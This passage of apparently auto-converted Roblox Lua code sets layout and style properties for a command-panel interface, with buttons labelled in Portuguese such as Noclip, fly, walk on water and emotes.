Converted["_Favoritar10"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar10"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar10"].ZIndex = 4
Converted["_Favoritar10"].AutoLocalize = false
Converted["_Favoritar10"].Name = "Favoritar"
Converted["_Favoritar10"].Parent = Converted["_CmdEspiao"]

Converted["_Limite25"].MaxTextSize = 24
Converted["_Limite25"].Name = "Limite"
Converted["_Limite25"].Parent = Converted["_Favoritar10"]

Converted["_Executar10"].Name = "Executar"
Converted["_Executar10"].Parent = Converted["_CmdEspiao"]

Converted["_CmdNoclip"].Font = Enum.Font.FredokaOne
Converted["_CmdNoclip"].Text = ""
Converted["_CmdNoclip"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdNoclip"].TextScaled = true
Converted["_CmdNoclip"].TextSize = 14
Converted["_CmdNoclip"].TextWrapped = true
Converted["_CmdNoclip"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdNoclip"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdNoclip"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdNoclip"].BorderSizePixel = 0
Converted["_CmdNoclip"].LayoutOrder = 11
Converted["_CmdNoclip"].Position = UDim2.new(0.50999999, 0, 0.24000001, 0)
Converted["_CmdNoclip"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdNoclip"].Name = "CmdNoclip"
Converted["_CmdNoclip"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint45"].MaxTextSize = 20
Converted["_UITextSizeConstraint45"].Parent = Converted["_CmdNoclip"]

Converted["_UICorner41"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner41"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner41"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner41"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner41"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner41"].Parent = Converted["_CmdNoclip"]

Converted["_Titulo17"].Font = Enum.Font.FredokaOne
Converted["_Titulo17"].Text = "Noclip"
Converted["_Titulo17"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo17"].TextScaled = true
Converted["_Titulo17"].TextSize = 14
Converted["_Titulo17"].TextWrapped = true
Converted["_Titulo17"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo17"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo17"].BackgroundTransparency = 1
Converted["_Titulo17"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo17"].BorderSizePixel = 0
Converted["_Titulo17"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo17"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo17"].AutoLocalize = false
Converted["_Titulo17"].Name = "Titulo"
Converted["_Titulo17"].Parent = Converted["_CmdNoclip"]

Converted["_UITextSizeConstraint46"].MaxTextSize = 17
Converted["_UITextSizeConstraint46"].Parent = Converted["_Titulo17"]

Converted["_Atalho11"].Font = Enum.Font.FredokaOne
Converted["_Atalho11"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho11"].PlaceholderText = "—"
Converted["_Atalho11"].Text = ""
Converted["_Atalho11"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho11"].TextScaled = true
Converted["_Atalho11"].TextSize = 15
Converted["_Atalho11"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho11"].TextWrapped = true
Converted["_Atalho11"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho11"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho11"].BorderSizePixel = 0
Converted["_Atalho11"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho11"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho11"].ZIndex = 3
Converted["_Atalho11"].AutoLocalize = false
Converted["_Atalho11"].Name = "Atalho"
Converted["_Atalho11"].Parent = Converted["_CmdNoclip"]

Converted["_UICorner42"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner42"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner42"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner42"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner42"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner42"].Parent = Converted["_Atalho11"]

Converted["_UITextSizeConstraint47"].MaxTextSize = 16
Converted["_UITextSizeConstraint47"].Parent = Converted["_Atalho11"]

Converted["_UIStroke14"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke14"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke14"].Parent = Converted["_CmdNoclip"]

Converted["_Favoritar11"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar11"].Text = "?"
Converted["_Favoritar11"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar11"].TextScaled = true
Converted["_Favoritar11"].TextWrapped = true
Converted["_Favoritar11"].BackgroundTransparency = 1
Converted["_Favoritar11"].BorderSizePixel = 0
Converted["_Favoritar11"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar11"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar11"].ZIndex = 4
Converted["_Favoritar11"].AutoLocalize = false
Converted["_Favoritar11"].Name = "Favoritar"
Converted["_Favoritar11"].Parent = Converted["_CmdNoclip"]

Converted["_Limite26"].MaxTextSize = 24
Converted["_Limite26"].Name = "Limite"
Converted["_Limite26"].Parent = Converted["_Favoritar11"]

Converted["_Executar11"].Name = "Executar"
Converted["_Executar11"].Parent = Converted["_CmdNoclip"]

Converted["_UICorner43"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner43"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner43"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner43"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner43"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner43"].Parent = Converted["_Acoes"]

Converted["_CmdFantasma"].Font = Enum.Font.FredokaOne
Converted["_CmdFantasma"].Text = ""
Converted["_CmdFantasma"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdFantasma"].TextScaled = true
Converted["_CmdFantasma"].TextSize = 14
Converted["_CmdFantasma"].TextWrapped = true
Converted["_CmdFantasma"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdFantasma"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdFantasma"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdFantasma"].BorderSizePixel = 0
Converted["_CmdFantasma"].LayoutOrder = 13
Converted["_CmdFantasma"].Position = UDim2.new(0.0177050699, 0, 0.480000049, 0)
Converted["_CmdFantasma"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdFantasma"].Name = "CmdFantasma"
Converted["_CmdFantasma"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint48"].MaxTextSize = 20
Converted["_UITextSizeConstraint48"].Parent = Converted["_CmdFantasma"]

Converted["_UICorner44"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner44"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner44"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner44"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner44"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner44"].Parent = Converted["_CmdFantasma"]

Converted["_Titulo18"].Font = Enum.Font.FredokaOne
Converted["_Titulo18"].Text = "Ver fantasma"
Converted["_Titulo18"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo18"].TextScaled = true
Converted["_Titulo18"].TextSize = 14
Converted["_Titulo18"].TextWrapped = true
Converted["_Titulo18"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo18"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo18"].BackgroundTransparency = 1
Converted["_Titulo18"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo18"].BorderSizePixel = 0
Converted["_Titulo18"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo18"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo18"].AutoLocalize = false
Converted["_Titulo18"].Name = "Titulo"
Converted["_Titulo18"].Parent = Converted["_CmdFantasma"]

Converted["_UITextSizeConstraint49"].MaxTextSize = 17
Converted["_UITextSizeConstraint49"].Parent = Converted["_Titulo18"]

Converted["_Atalho12"].Font = Enum.Font.FredokaOne
Converted["_Atalho12"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho12"].PlaceholderText = "—"
Converted["_Atalho12"].Text = ""
Converted["_Atalho12"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho12"].TextScaled = true
Converted["_Atalho12"].TextSize = 15
Converted["_Atalho12"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho12"].TextWrapped = true
Converted["_Atalho12"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho12"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho12"].BorderSizePixel = 0
Converted["_Atalho12"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho12"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho12"].ZIndex = 3
Converted["_Atalho12"].AutoLocalize = false
Converted["_Atalho12"].Name = "Atalho"
Converted["_Atalho12"].Parent = Converted["_CmdFantasma"]

Converted["_UICorner45"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner45"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner45"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner45"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner45"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner45"].Parent = Converted["_Atalho12"]

Converted["_UITextSizeConstraint50"].MaxTextSize = 16
Converted["_UITextSizeConstraint50"].Parent = Converted["_Atalho12"]

Converted["_UIStroke15"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke15"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke15"].Parent = Converted["_CmdFantasma"]

Converted["_Favoritar12"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar12"].Text = "?"
Converted["_Favoritar12"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar12"].TextScaled = true
Converted["_Favoritar12"].TextWrapped = true
Converted["_Favoritar12"].BackgroundTransparency = 1
Converted["_Favoritar12"].BorderSizePixel = 0
Converted["_Favoritar12"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar12"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar12"].ZIndex = 4
Converted["_Favoritar12"].AutoLocalize = false
Converted["_Favoritar12"].Name = "Favoritar"
Converted["_Favoritar12"].Parent = Converted["_CmdFantasma"]

Converted["_Limite27"].MaxTextSize = 24
Converted["_Limite27"].Name = "Limite"
Converted["_Limite27"].Parent = Converted["_Favoritar12"]

Converted["_Executar12"].Name = "Executar"
Converted["_Executar12"].Parent = Converted["_CmdFantasma"]

Converted["_CmdVoar"].Font = Enum.Font.FredokaOne
Converted["_CmdVoar"].Text = ""
Converted["_CmdVoar"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdVoar"].TextScaled = true
Converted["_CmdVoar"].TextSize = 14
Converted["_CmdVoar"].TextWrapped = true
Converted["_CmdVoar"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdVoar"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdVoar"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdVoar"].BorderSizePixel = 0
Converted["_CmdVoar"].LayoutOrder = 5
Converted["_CmdVoar"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_CmdVoar"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdVoar"].Name = "CmdVoar"
Converted["_CmdVoar"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint51"].MaxTextSize = 20
Converted["_UITextSizeConstraint51"].Parent = Converted["_CmdVoar"]

Converted["_UICorner46"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner46"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner46"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner46"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner46"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner46"].Parent = Converted["_CmdVoar"]

Converted["_Titulo19"].Font = Enum.Font.FredokaOne
Converted["_Titulo19"].Text = "Voar"
Converted["_Titulo19"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo19"].TextScaled = true
Converted["_Titulo19"].TextSize = 14
Converted["_Titulo19"].TextWrapped = true
Converted["_Titulo19"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo19"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo19"].BackgroundTransparency = 1
Converted["_Titulo19"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo19"].BorderSizePixel = 0
Converted["_Titulo19"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo19"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo19"].AutoLocalize = false
Converted["_Titulo19"].Name = "Titulo"
Converted["_Titulo19"].Parent = Converted["_CmdVoar"]

Converted["_UITextSizeConstraint52"].MaxTextSize = 17
Converted["_UITextSizeConstraint52"].Parent = Converted["_Titulo19"]

Converted["_Atalho13"].Font = Enum.Font.FredokaOne
Converted["_Atalho13"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho13"].PlaceholderText = "—"
Converted["_Atalho13"].Text = ""
Converted["_Atalho13"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho13"].TextScaled = true
Converted["_Atalho13"].TextSize = 15
Converted["_Atalho13"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho13"].TextWrapped = true
Converted["_Atalho13"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho13"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho13"].BorderSizePixel = 0
Converted["_Atalho13"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho13"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho13"].ZIndex = 3
Converted["_Atalho13"].AutoLocalize = false
Converted["_Atalho13"].Name = "Atalho"
Converted["_Atalho13"].Parent = Converted["_CmdVoar"]

Converted["_UICorner47"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner47"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner47"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner47"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner47"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner47"].Parent = Converted["_Atalho13"]

Converted["_UITextSizeConstraint53"].MaxTextSize = 16
Converted["_UITextSizeConstraint53"].Parent = Converted["_Atalho13"]

Converted["_UIStroke16"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke16"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke16"].Parent = Converted["_CmdVoar"]

Converted["_Favoritar13"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar13"].Text = "?"
Converted["_Favoritar13"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar13"].TextScaled = true
Converted["_Favoritar13"].TextWrapped = true
Converted["_Favoritar13"].BackgroundTransparency = 1
Converted["_Favoritar13"].BorderSizePixel = 0
Converted["_Favoritar13"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar13"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar13"].ZIndex = 4
Converted["_Favoritar13"].AutoLocalize = false
Converted["_Favoritar13"].Name = "Favoritar"
Converted["_Favoritar13"].Parent = Converted["_CmdVoar"]

Converted["_Limite28"].MaxTextSize = 24
Converted["_Limite28"].Name = "Limite"
Converted["_Limite28"].Parent = Converted["_Favoritar13"]

Converted["_Executar13"].Name = "Executar"
Converted["_Executar13"].Parent = Converted["_CmdVoar"]

Converted["_CmdEmotes"].Font = Enum.Font.FredokaOne
Converted["_CmdEmotes"].Text = ""
Converted["_CmdEmotes"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdEmotes"].TextScaled = true
Converted["_CmdEmotes"].TextSize = 14
Converted["_CmdEmotes"].TextWrapped = true
Converted["_CmdEmotes"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdEmotes"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdEmotes"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdEmotes"].BorderSizePixel = 0
Converted["_CmdEmotes"].LayoutOrder = 9
Converted["_CmdEmotes"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_CmdEmotes"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdEmotes"].Name = "CmdEmotes"
Converted["_CmdEmotes"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint54"].MaxTextSize = 20
Converted["_UITextSizeConstraint54"].Parent = Converted["_CmdEmotes"]

Converted["_UICorner48"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner48"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner48"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner48"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner48"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner48"].Parent = Converted["_CmdEmotes"]

Converted["_Titulo20"].Font = Enum.Font.FredokaOne
Converted["_Titulo20"].Text = "Emotes"
Converted["_Titulo20"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo20"].TextScaled = true
Converted["_Titulo20"].TextSize = 14
Converted["_Titulo20"].TextWrapped = true
Converted["_Titulo20"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo20"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo20"].BackgroundTransparency = 1
Converted["_Titulo20"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo20"].BorderSizePixel = 0
Converted["_Titulo20"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo20"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo20"].AutoLocalize = false
Converted["_Titulo20"].Name = "Titulo"
Converted["_Titulo20"].Parent = Converted["_CmdEmotes"]

Converted["_UITextSizeConstraint55"].MaxTextSize = 17
Converted["_UITextSizeConstraint55"].Parent = Converted["_Titulo20"]

Converted["_Atalho14"].Font = Enum.Font.FredokaOne
Converted["_Atalho14"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho14"].PlaceholderText = "—"
Converted["_Atalho14"].Text = ""
Converted["_Atalho14"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho14"].TextScaled = true
Converted["_Atalho14"].TextSize = 15
Converted["_Atalho14"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho14"].TextWrapped = true
Converted["_Atalho14"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho14"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho14"].BorderSizePixel = 0
Converted["_Atalho14"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho14"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho14"].ZIndex = 3
Converted["_Atalho14"].AutoLocalize = false
Converted["_Atalho14"].Name = "Atalho"
Converted["_Atalho14"].Parent = Converted["_CmdEmotes"]

Converted["_UICorner49"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner49"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner49"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner49"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner49"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner49"].Parent = Converted["_Atalho14"]

Converted["_UITextSizeConstraint56"].MaxTextSize = 16
Converted["_UITextSizeConstraint56"].Parent = Converted["_Atalho14"]

Converted["_UIStroke17"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke17"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke17"].Parent = Converted["_CmdEmotes"]

Converted["_Favoritar14"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar14"].Text = "?"
Converted["_Favoritar14"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar14"].TextScaled = true
Converted["_Favoritar14"].TextWrapped = true
Converted["_Favoritar14"].BackgroundTransparency = 1
Converted["_Favoritar14"].BorderSizePixel = 0
Converted["_Favoritar14"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar14"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar14"].ZIndex = 4
Converted["_Favoritar14"].AutoLocalize = false
Converted["_Favoritar14"].Name = "Favoritar"
Converted["_Favoritar14"].Parent = Converted["_CmdEmotes"]

Converted["_Limite29"].MaxTextSize = 24
Converted["_Limite29"].Name = "Limite"
Converted["_Limite29"].Parent = Converted["_Favoritar14"]

Converted["_Executar14"].Name = "Executar"
Converted["_Executar14"].Parent = Converted["_CmdEmotes"]

Converted["_CmdAndarAgua"].Font = Enum.Font.FredokaOne
Converted["_CmdAndarAgua"].Text = ""
Converted["_CmdAndarAgua"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdAndarAgua"].TextScaled = true
Converted["_CmdAndarAgua"].TextSize = 14
Converted["_CmdAndarAgua"].TextWrapped = true
Converted["_CmdAndarAgua"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdAndarAgua"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdAndarAgua"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdAndarAgua"].BorderSizePixel = 0
Converted["_CmdAndarAgua"].LayoutOrder = 12
Converted["_CmdAndarAgua"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_CmdAndarAgua"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdAndarAgua"].Name = "CmdAndarAgua"
Converted["_CmdAndarAgua"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint57"].MaxTextSize = 20
Converted["_UITextSizeConstraint57"].Parent = Converted["_CmdAndarAgua"]

Converted["_UICorner50"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner50"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner50"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner50"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner50"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner50"].Parent = Converted["_CmdAndarAgua"]

Converted["_Titulo21"].Font = Enum.Font.FredokaOne
Converted["_Titulo21"].Text = "Andar na água"
Converted["_Titulo21"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo21"].TextScaled = true
Converted["_Titulo21"].TextSize = 14
Converted["_Titulo21"].TextWrapped = true
Converted["_Titulo21"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo21"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo21"].BackgroundTransparency = 1
Converted["_Titulo21"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo21"].BorderSizePixel = 0
Converted["_Titulo21"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo21"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo21"].AutoLocalize = false
Converted["_Titulo21"].Name = "Titulo"
Converted["_Titulo21"].Parent = Converted["_CmdAndarAgua"]

Converted["_UITextSizeConstraint58"].MaxTextSize = 17
Converted["_UITextSizeConstraint58"].Parent = Converted["_Titulo21"]

Converted["_Atalho15"].Font = Enum.Font.FredokaOne
Converted["_Atalho15"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho15"].PlaceholderText = "—"
Converted["_Atalho15"].Text = ""
Converted["_Atalho15"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho15"].TextScaled = true
Converted["_Atalho15"].TextSize = 15
Converted["_Atalho15"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho15"].TextWrapped = true
Converted["_Atalho15"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho15"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho15"].BorderSizePixel = 0
Converted["_Atalho15"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho15"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho15"].ZIndex = 3
Converted["_Atalho15"].AutoLocalize = false
Converted["_Atalho15"].Name = "Atalho"
Converted["_Atalho15"].Parent = Converted["_CmdAndarAgua"]

Converted["_UICorner51"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner51"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner51"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner51"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner51"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner51"].Parent = Converted["_Atalho15"]

Converted["_UITextSizeConstraint59"].MaxTextSize = 16
Converted["_UITextSizeConstraint59"].Parent = Converted["_Atalho15"]

Converted["_UIStroke18"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke18"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke18"].Parent = Converted["_CmdAndarAgua"]

Converted["_Favoritar15"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar15"].Text = "?"
Converted["_Favoritar15"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar15"].TextScaled = true
Converted["_Favoritar15"].TextWrapped = true
Converted["_Favoritar15"].BackgroundTransparency = 1
Converted["_Favoritar15"].BorderSizePixel = 0
Converted["_Favoritar15"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar15"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar15"].ZIndex = 4
Converted["_Favoritar15"].AutoLocalize = false
Converted["_Favoritar15"].Name = "Favoritar"
Converted["_Favoritar15"].Parent = Converted["_CmdAndarAgua"]

Converted["_Limite30"].MaxTextSize = 24
Converted["_Limite30"].Name = "Limite"
Converted["_Limite30"].Parent = Converted["_Favoritar15"]

Converted["_Executar15"].Name = "Executar"
Converted["_Executar15"].Parent = Converted["_CmdAndarAgua"]

Converted["_CmdCameraLivre"].Font = Enum.Font.FredokaOne
Converted["_CmdCameraLivre"].Text = ""
Converted["_CmdCameraLivre"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdCameraLivre"].TextScaled = true
Converted["_CmdCameraLivre"].TextSize = 14
Converted["_CmdCameraLivre"].TextWrapped = true
Converted["_CmdCameraLivre"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdCameraLivre"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
